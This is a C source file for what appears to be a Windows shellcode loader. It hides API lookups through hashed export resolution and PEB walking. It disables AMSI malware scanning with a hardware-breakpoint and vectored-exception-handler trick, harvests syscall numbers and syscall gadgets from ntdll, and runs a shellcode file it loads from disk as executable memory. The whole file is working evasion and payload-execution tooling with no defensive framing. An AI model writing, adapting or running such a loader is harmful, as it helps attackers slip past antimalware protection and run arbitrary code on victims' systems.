#include "hwbp_amsi.h"
#include <windows.h>
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <intrin.h>


static void* _get_ntdll_base(void) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;
    return *(void**)((unsigned char*)peb + 0x10);
}

static unsigned long _hash_string(const char* str) {
    unsigned long h = 5381;
    int c;
    while ((c = *str++)) h = ((h << 5) + h) + c;
    return h;
}

static void* _resolve_export(void* module, unsigned long hash_target) {
    if (!module) return 0;

    unsigned char* base = (unsigned char*)module;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    if (nt_offset > 1024) return 0;

    unsigned int nt_sig = *(unsigned int*)(base + nt_offset);
    if (nt_sig != 0x4550) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));
        if (_hash_string((const char*)name_addr) == hash_target) {
            unsigned short ord = ords_ptr[i];
            return (void*)(base + *(unsigned int*)(funcs_ptr + (ord * 4)));
        }
    }

    return 0;
}


static void* _veh_handle = 0;
static void* _amsi_scan_addr = 0;

static long _veh_handler(struct _EXCEPTION_POINTERS* exc_info) {
    if (!exc_info) return EXCEPTION_CONTINUE_SEARCH;

    if (exc_info->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP)
        return EXCEPTION_CONTINUE_SEARCH;

    #if defined(_WIN64)
    if (exc_info->ContextRecord->Rip != (unsigned long long)_amsi_scan_addr)
        return EXCEPTION_CONTINUE_SEARCH;
    exc_info->ContextRecord->Rax = 0;
    #else
    if (exc_info->ContextRecord->Eip != (unsigned long)_amsi_scan_addr)
        return EXCEPTION_CONTINUE_SEARCH;
    exc_info->ContextRecord->Eax = 0;
    #endif

    return EXCEPTION_CONTINUE_EXECUTION;
}

typedef void* (NTAPI *fn_veh)(long, void*);

static int _set_dr0(void* addr) {
    CONTEXT ctx = {0};
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;

    if (!GetThreadContext(GetCurrentThread(), &ctx))
        return 0;

    #if defined(_WIN64)
    ctx.Dr0 = (unsigned long long)addr;
    #else
    ctx.Dr0 = (unsigned long)addr;
    #endif

    ctx.Dr7 = (ctx.Dr7 & ~0xF) | 0x1;

    if (!SetThreadContext(GetCurrentThread(), &ctx))
        return 0;

    return 1;
}

static void* _get_amsi_module(void) {
    void* h = GetModuleHandleA("amsi.dll");
    if (!h) {
        h = LoadLibraryA("amsi.dll");
        if (!h) return 0;
    }
    return h;
}


int _patch_amsi(void) {
    void* amsi_base = _get_amsi_module();
    if (!amsi_base) return 0;

    void* target = _resolve_export(amsi_base, 0x29FCD18EU);
    if (!target) return 0;

    _amsi_scan_addr = target;

    fn_veh add_veh = (fn_veh)GetProcAddress(GetModuleHandleA("kernel32.dll"), "AddVectoredExceptionHandler");
    if (!add_veh) return 0;

    _veh_handle = add_veh(1, (void*)_veh_handler);
    if (!_veh_handle) return 0;

    if (!_set_dr0(target)) return 0;

    return 1;
}


int _resolve_ssn(void* ntdll, const char* func_name, unsigned short* ssn) {
    if (!ntdll || !func_name || !ssn) return 0;

    unsigned char* base = (unsigned char*)ntdll;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    unsigned int nt_sig = *(unsigned int*)(base + nt_offset);
    if (nt_sig != 0x4550) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));

        int match = 1;
        unsigned int j = 0;
        while (func_name[j] && name_addr[j]) {
            if (func_name[j] != name_addr[j]) {
                match = 0;
                break;
            }
            j++;
        }

        if (!match || func_name[j] != 0 || name_addr[j] != 0) continue;

        unsigned short ord = ords_ptr[i];
        unsigned char* func_addr = base + *(unsigned int*)(funcs_ptr + (ord * 4));

        unsigned char opcode_1 = func_addr[0];
        unsigned char opcode_2 = func_addr[1];

        if (opcode_1 == 0x4C && opcode_2 == 0x8B) {
            unsigned char ssn_byte = func_addr[4];
            unsigned char check_byte = func_addr[5];

            if (check_byte == 0xC3 || (check_byte == 0x90 && func_addr[6] == 0xC3)) {
                *ssn = (unsigned short)ssn_byte;
                return 1;
            }
        }
    }

    return 0;
}


void** _build_gadget_pool(void* ntdll, unsigned int* count) {
    if (!ntdll || !count) return 0;

    void** pool = (void**)malloc(256 * sizeof(void*));
    if (!pool) return 0;

    unsigned char* base = (unsigned char*)ntdll;
    unsigned char* text_start = base + 0x1000;
    unsigned char* text_end = base + 0x100000;
    unsigned int found = 0;

    for (unsigned char* ptr = text_start; ptr < text_end - 2; ptr++) {
        if (ptr[0] == 0x0F && ptr[1] == 0x05 && ptr[2] == 0xC3) {
            if (found < 256) {
                pool[found] = (void*)ptr;
                found++;
            }
        }
    }

    *count = found;
    return pool;
}


int main(int argc, char* argv[]) {
    if (argc < 2) {
        printf("[ERROR] Usage: loader.exe <shellcode.bin>\n");
        return 1;
    }

    FILE* fp = fopen(argv[1], "rb");
    if (!fp) {
        printf("[ERROR] Cannot open shellcode file: %s\n", argv[1]);
        return 1;
    }

    fseek(fp, 0, SEEK_END);
    unsigned long payload_size = ftell(fp);
    fseek(fp, 0, SEEK_SET);

    unsigned char* payload = (unsigned char*)malloc(payload_size);
    if (!payload) {
        printf("[ERROR] Memory allocation failed\n");
        fclose(fp);
        return 1;
    }

    if (fread(payload, 1, payload_size, fp) != payload_size) {
        printf("[ERROR] Failed to read shellcode\n");
        free(payload);
        fclose(fp);
        return 1;
    }

    fclose(fp);

    printf("[INFO] Loaded shellcode: %lu bytes\n", payload_size);

    void* base = (void*)payload;

    if (!VirtualProtect(base, payload_size, PAGE_EXECUTE_READWRITE, &(unsigned long){0})) {
        printf("[ERROR] VirtualProtect failed\n");
        free(payload);
        return 1;
    }

    printf("[INFO] Executing shellcode...\n");
    ((void (*)())base)();

    printf("[INFO] Shellcode returned\n");
    free(payload);
    return 0;
}
